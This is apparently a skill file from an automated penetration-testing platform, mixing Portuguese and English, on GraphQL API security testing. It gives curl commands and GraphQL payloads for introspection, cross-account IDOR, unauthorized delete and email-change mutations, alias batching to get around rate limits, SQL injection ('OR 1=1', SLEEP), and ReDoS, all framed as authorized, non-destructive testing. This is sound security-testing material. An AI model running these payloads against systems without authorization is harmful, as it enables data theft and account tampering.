---
skill_id: skill.family.graphql_api
name: GraphQL / API Security
version: 1.1.0
category: vulnerability_testing
family_id: graphql_api
phase_ids:
- P04
- P08
- P16
status: approved
supported_target_types:
- url
- subdomain
- domain
risk_level: medium
noise_level: medium
requires_authorization: true
required_tools:
- nuclei-graphql
optional_tools:
- nuclei-swagger
- api-skill-top20
- zap-api
fallback_tools:
- nuclei-swagger
- api-skill-top20
evidence_required:
- request_response_pair
- validation_signal
exit_criteria:
  minimum_tools_attempted: 1
  minimum_evidence_items: 1
  validator_required: true
retry_policy:
  max_attempts: 2
  change_payload_on_retry: true
attack_chain_opportunities: []
allowed_execution_modes:
- safe_validation
- controlled_pentest
safety_rules:
  destructive_payloads_allowed: false
  scope_guard_required: true
legacy_skill_ids:
- skill.vuln.graphql
aliases:
- graphql
- introspection enabled
- graphql disclosure
- api key exposure
- graphql injection
- alias batching
- api security
source_report_ids: []
changelog:
- version: 1.0.0
  date: '2026-11-24'
  change: Unificação na família canônica graphql_api (skill.family.*), derivada de test_families.py
  requires_human_review: false
---
# Objective

GraphQL / API Security — Introspection habilitada em produção / schema exposto / autorização por campo ausente.

Família canônica `graphql_api` (registro: `backend/app/services/test_families.py`).
IDs legados que creditam esta família: `skill.vuln.graphql`.

# When To Use

- Fase(s) primária(s): P16
- Fases relacionadas: P04, P08, P16
- Gatilhos/aliases: graphql, introspection enabled, graphql disclosure, api key exposure, graphql injection, alias batching, api security

# Preconditions

- Superfície correspondente descoberta nas fases de recon (P01–P09)
- Autorização de teste ativo conforme `safety_rules`
- Ferramentas da família disponíveis no runner: `nuclei-graphql`

# Execution Strategy

1. introspection off? tentar field suggestion / alias batching
2. autorização por campo: query aninhada cruzando objeto de outro usuário (liga com bola_bfla)

# Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| nuclei-graphql | templates GraphQL | stage 1 |
| api-skill-top20 | bateria API Top 20 | stage 2 |

# Payload Candidates

- `{"query":"{__schema{queryType{name}}}"}`

# Expected Evidence

| Evidence Type | Description | Required |
|--------------|-------------|---------|
- strong: schema retornado pela introspection
- strong: dado de outro tenant via query aninhada
- weak: endpoint /graphql existente sem exposição

Política de evidência: graphql: endpoint existente ≠ vulnerável; exigir exposição de schema/dado

# Validation Logic

- **Sinal de confirmação**: Introspection habilitada em produção / schema exposto / autorização por campo ausente.
- **Método seguro**: Query de introspection mínima e leitura de schema — sem mutações.
- **Ferramentas de confirmação**: `nuclei-graphql`, `api-skill-top20`

Status: `validated` somente com o sinal forte; evidência fraca = `candidate`;
ausência de superfície = `not_applicable` (nunca silêncio).

# Retry Strategy

- Tentativa 1: ferramenta primária da família
- Tentativa 2: fallback com encoding/payload alternativo (ver pack operacional)

# Post-Execution Updates

```json
{
  "cross_phase_memory.graphql_api": ["<achados da família>"],
  "phase_ledger.<fase>.status": "completed|partial|blocked",
  "family": "graphql_api"
}
```

# Changelog

### 1.1.0
- Consolidado o conteúdo detalhado das skills legadas (skill.vuln.graphql) nesta família.

### 1.0.0
- Source: unificação de nomenclatura (skill.family.*) — registro canônico de famílias
- Approved by: platform
- Approved at: 2026-11-24T00:00:00Z

## Técnicas Detalhadas (Consolidado das Skills Legadas)

### skill.vuln.graphql — GraphQL Security Risk Assessment

> Fonte: `skills/vulnerability_testing/graphql.md` (superseded_by skill.family.graphql_api)

### Objective

Assess GraphQL security risk by validating authorization, data exposure, schema control boundaries and injection vectors. GraphQL's flexible query interface exposes more attack surface than REST: type introspection reveals the full schema, object relationships can traverse authorization boundaries, and batch queries can amplify injection or rate-limit bypass.

### When To Use

Use when reports or memory mention:
- GraphQL endpoint (`/graphql`, `/api/graphql`, `/gql`)
- Introspection enabled in production (`__schema`, `__type`)
- Unauthorized field access (private email, credit card, billing data)
- GraphQL IDOR (object ID substitution in query variables)
- Batch query abuse (alias flooding, query depth attacks)
- SQL injection via GraphQL parameters
- Mutations accessible without proper authorization
- Disabled account retaining GraphQL access

### Preconditions

- GraphQL endpoint and operation are in scope.
- Test identities or roles are available when authorization is assessed.
- Queries are read-only unless a disposable object and approval exist.

### Offensive Reasoning

- O que essa descoberta pode permitir? Unauthorized data access or mutation through a flexible API surface.
- Isso pode gerar pivo? Yes, GraphQL often exposes connected objects and metadata.
- Isso pode expor credenciais? It may expose tokens or private metadata if authorization is weak.
- Isso pode aumentar superficie? Yes, schema relationships expand accessible object paths.
- Isso pode virar cadeia de risco? Yes, GraphQL IDOR can chain to data exposure or account boundary failure.

Common HackerOne GraphQL patterns (TOPGRAPHQL):
- **Introspection enabled**: Full schema exposed → reveals mutation names, field names, private types.
- **Field-level IDOR**: `query { user(id: "OTHER_ID") { email, creditCard } }` returns unauthorized data.
- **Authorization bypass via schema traversal**: Start from allowed node, traverse relationships to restricted data.
- **Disabled account access**: Account deactivated but GraphQL session still works.
- **Mutation without permission**: `mutation { deleteReport(id: "VICTIM_REPORT") }` executes without ownership check.
- **Alias batch abuse**: `{ a: user(id:1){email} b: user(id:2){email} ... z: user(id:26){email} }` — rate limits bypass.
- **SQL injection via GraphQL**: `query { users(filter: "' OR 1=1 --") }` — GraphQL variables passed to SQL.
- **Negative cost query**: Query with negative complexity consumes no rate-limit budget, enabling infinite queries.

### Execution Strategy

**HOW to find the GraphQL endpoint:**
```bash
### Common GraphQL endpoints
for path in "graphql" "api/graphql" "gql" "query" "graphql/console" \
            "graphiql" "altair" "playground" "v1/graphql" "api/v1/graphql"; do
  status=$(curl -s -o /dev/null -w "%{http_code}" "https://target.com/$path")
  echo "/$path → HTTP $status"
done

### GraphQL responds to POST with JSON Content-Type
curl -s -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query":"{ __typename }"}' | grep -i "typename\|errors"
```

**HOW to test introspection:**
```bash
### Full introspection query (only when authorized)
curl -s -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer YOUR_TOKEN" \
  -d '{"query":"{ __schema { queryType { name } mutationType { name } types { name kind fields { name type { name kind } } } } }"}' \
  | python3 -m json.tool | tee introspection_result.json

### Quick check: is introspection enabled?
curl -s -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query":"{ __schema { queryType { name } } }"}' \
  | grep -i "queryType\|errors\|disabled"
```

**HOW to test GraphQL IDOR (same technique as REST IDOR but via query variables):**
```bash
### Step 1: Account A queries their own data
curl -s -X POST "https://target.com/graphql" \
  -H "Authorization: Bearer TOKEN_ACCOUNT_A" \
  -H "Content-Type: application/json" \
  -d '{"query":"query GetUser($id: ID!) { user(id: $id) { email phone creditCard { last4 } } }",
      "variables":{"id":"ACCOUNT_A_ID"}}' \
  | python3 -m json.tool > graphql_a_baseline.json

### Step 2: Account B queries Account A's ID
curl -s -X POST "https://target.com/graphql" \
  -H "Authorization: Bearer TOKEN_ACCOUNT_B" \
  -H "Content-Type: application/json" \
  -d '{"query":"query GetUser($id: ID!) { user(id: $id) { email phone creditCard { last4 } } }",
      "variables":{"id":"ACCOUNT_A_ID"}}' \
  | python3 -m json.tool > graphql_b_idor.json

### Step 3: Diff
diff graphql_a_baseline.json graphql_b_idor.json
```

**HOW to test unauthorized mutations:**
```bash
### Test if Account B can delete/modify Account A's resources
curl -s -X POST "https://target.com/graphql" \
  -H "Authorization: Bearer TOKEN_ACCOUNT_B" \
  -H "Content-Type: application/json" \
  -d '{"query":"mutation { deleteReport(id: \"ACCOUNT_A_REPORT_ID\") { success } }"}' \
  | grep -i "success\|error\|unauthorized"
### If success: true — unauthorized mutation confirmed
```

**HOW to test alias batch flooding (rate limit bypass):**
```bash
### Send 10 field requests in a single query via aliases
curl -s -X POST "https://target.com/graphql" \
  -H "Authorization: Bearer TOKEN_ACCOUNT_B" \
  -H "Content-Type: application/json" \
  -d '{"query":"{ a: user(id:\"ID1\"){email} b: user(id:\"ID2\"){email} c: user(id:\"ID3\"){email} d: user(id:\"ID4\"){email} e: user(id:\"ID5\"){email} }"}' \
  | python3 -m json.tool
### If all return data: batch aliases bypass per-request rate limits
```

**HOW to test disabled account GraphQL access:**
```bash
### Step 1: Deactivate test account via normal UI flow
### Step 2: Try GraphQL with the deactivated account's session token
curl -s -X POST "https://target.com/graphql" \
  -H "Authorization: Bearer DEACTIVATED_ACCOUNT_TOKEN" \
  -d '{"query":"{ currentUser { email } }"}' \
  | grep -i "email\|null\|error\|unauthorized"
### If returns email: deactivated account retains GraphQL access
```

**HOW to test SQL injection via GraphQL:**
```bash
### Test filter/search parameters for SQL injection
curl -s -X POST "https://target.com/graphql" \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"query":"{ users(filter: \"1 AND SLEEP(3)\") { id email } }"}' \
  -w "\n--- TIME: %{time_total}s ---\n"
### If response takes 3+ seconds: time-based SQLi via GraphQL parameter
```

### Tool Mapping

- curl: execute minimal GraphQL operation and capture response.
- curl-headers: capture auth/session/header context.
- nuclei: optional passive GraphQL exposure templates.
- manual_http_probe: fallback for complex authenticated flows.

### Payload Candidates

Introspection:
```graphql
{ __schema { types { name fields { name } } } }
{ __type(name: "User") { fields { name type { name } } } }
```

IDOR test:
```graphql
query { user(id: "OTHER_USER_ID") { email phone creditCard } }
```

Alias batch:
```graphql
{ a: user(id:"1"){email} b: user(id:"2"){email} c: user(id:"3"){email} }
```

Mutation test:
```graphql
mutation { deleteCertification(id: "VICTIM_CERT_ID") { success } }
mutation { updateEmail(userId: "OTHER_USER_ID", email: "attacker@test.com") { success } }
```

Negative cost (if rate limiting is query-complexity based):
```graphql
### Introspect for cost/weight directives: @cost, @complexity
### If negative cost is allowed: query { items(filter:"x") @cost(weight:-100) { id } }
```

### MCP Execution Requirements

Compile a Tool Plan for `curl` via MCP. Evidence must include operation name, variables, role/session context, response delta and negative control.

### Expected Evidence

For each GraphQL test:

- `graphql_endpoint`: URL and HTTP method used.
- `query_or_mutation`: exact GraphQL operation text.
- `variables`: variable values used (substitute real IDs with placeholders in report).
- `authorization_context`: which token/role was used.
- `response_body`: server response, formatted as JSON.
- `authorization_or_data_delta`: comparison between authorized and unauthorized responses.
- `negative_control`: valid account querying a non-existent/unauthorized ID returns expected error.
- `introspection_result`: schema dump if introspection is enabled (first 50 types only for evidence).
- `risk_context`: data class exposed, mutation impact, or rate limit bypass potential.

**HOW to confirm each issue:**
- **Introspection**: `__schema` returns full type list including non-public types → schema enumeration risk.
- **IDOR**: `diff` shows same data fields returned for Account B as Account A → unauthorized data access.
- **Unauthorized mutation**: mutation returns `success: true` → action executed without authorization.
- **Batch bypass**: Multiple alias queries in one request all return data → rate limiting ineffective.
- **SQLi via GraphQL**: Time delay in response when SQL timing payload injected → injection confirmed.

### Validation Logic

**HOW to validate — step by step:**

1. **Find the endpoint**: POST to `/graphql` with `{ __typename }` returns `{ "data": { "__typename": "Query" } }`.
2. **Test introspection**: Send `__schema` query; if it returns type definitions → introspection enabled.
3. **Test IDOR**: Account B queries Account A's ID → compare field values.
4. **Test mutations**: Account B runs mutation on Account A's object → check `success` field.
5. **Run negative control**: Account B queries non-existent ID → expects `null` or error, not Account A's data.

Status decisions:
- `validated`: Data exposure confirmed (Account B sees Account A's specific fields) OR unauthorized mutation executes successfully. Requires field-level evidence.
- `partial`: Introspection enabled (schema leak) but no authorization bypass confirmed, OR unauthorized mutation returns error but leaks error details with sensitive schema info.
- `inconclusive`: All queries return `null` or authorization errors for unauthorized operations.
- `blocked`: No test accounts, endpoint requires complex authentication not available in test.

### Retry Strategy

Retry with another authorized role, object ID or scope. Do not brute force IDs or enumerate schema aggressively.

If direct field query is blocked:
- Try traversing from an allowed parent node: `{ myAccount { orders { user { email } } } }` — may expose linked user data.
- Try querying via fragments to bypass field-level blocking.
- Try deprecated operations (check `isDeprecated` in introspection).

#### reddelexc Techniques (2.1.0)

##### Deactivated User Session Persistence
Some apps deactivate accounts but don't invalidate existing GraphQL sessions:
```bash
### 1. Create account, get access token
### 2. Admin deactivates the account (or test self-deactivation)
### 3. Use old token on GraphQL endpoint — confirm continued access
curl -sS -X POST 'https://target.com/graphql'   -H "Authorization: Bearer $DEACTIVATED_TOKEN"   -d '{"query": "{ currentUser { id email } }"}'
```
Expected: 401 Unauthorized. Actual: 200 with user data → session invalidation failure.

##### Negative-Cost Item / Rate-Limit Bypass via Aliases
```graphql
### Alias batching to bypass per-query rate limits
query { 
  a: expensiveOperation(input: "x")
  b: expensiveOperation(input: "y")
  c: expensiveOperation(input: "z")
  # ... repeat 1000 times in one request
}
```
Each alias is a separate resolver call but counts as ONE HTTP request against rate limits.

##### ReDoS via GraphQL Parameter (H1 report)
```graphql
### Inject ReDoS payload into string parameters
query { search(query: "aaaaaaaaaaaaaaaaaaaaaaaaab!") { results } }
### Or: pattern that causes catastrophic backtracking in the resolver's regex
```
Measure response time — if exponential with input length → ReDoS confirmed.

##### Hidden/Undocumented Operations
Even with introspection disabled, enumerate operations from JS bundles:
```bash
### Extract GraphQL operation names from JavaScript files
grep -oP 'query \K\w+|mutation \K\w+' app.*.js | sort -u
### Or from network requests in browser DevTools
```

### Chaining Opportunities

- GraphQL IDOR to data exposure (PII, payment, health).
- Introspection to mutation discovery to unauthorized action.
- Scoped token bypass to privilege boundary risk.
- GraphQL SQLi to database enumeration.
- Alias batch to rate-limit bypass for brute force.

### False Positive Controls

- Compare at least two roles or users.
- Confirm response is not cached public metadata.
- Keep missing preconditions explicit.
- Confirm IDOR by field-level data match, not just status code difference.

### Post-Execution Updates

Update API memory, hypotheses, evidence strength and report risk narrative.

#### Changelog

##### 2.1.0
- Source: reddelexc/hackerone-reports
- Change type: technique_enrichment
- Added: deactivated user session persistence, alias batching rate-limit bypass, ReDoS via GraphQL, undocumented operation enumeration from reddelexc TOPGRAPHQL.
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 2.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: major_improvement
- Added learning: Introspection query examples, IDOR via variables, unauthorized mutations, alias batch rate-limit bypass, disabled account access, SQLi via GraphQL parameters from TOPGRAPHQL.
- Added: exact curl commands for each vector, HOW to confirm each issue, diff methodology, negative cost pattern.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z

##### 1.0.0
- Source: reddelexc-hackerone-toplists-2026-05-20
- Change type: initial_skill
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z
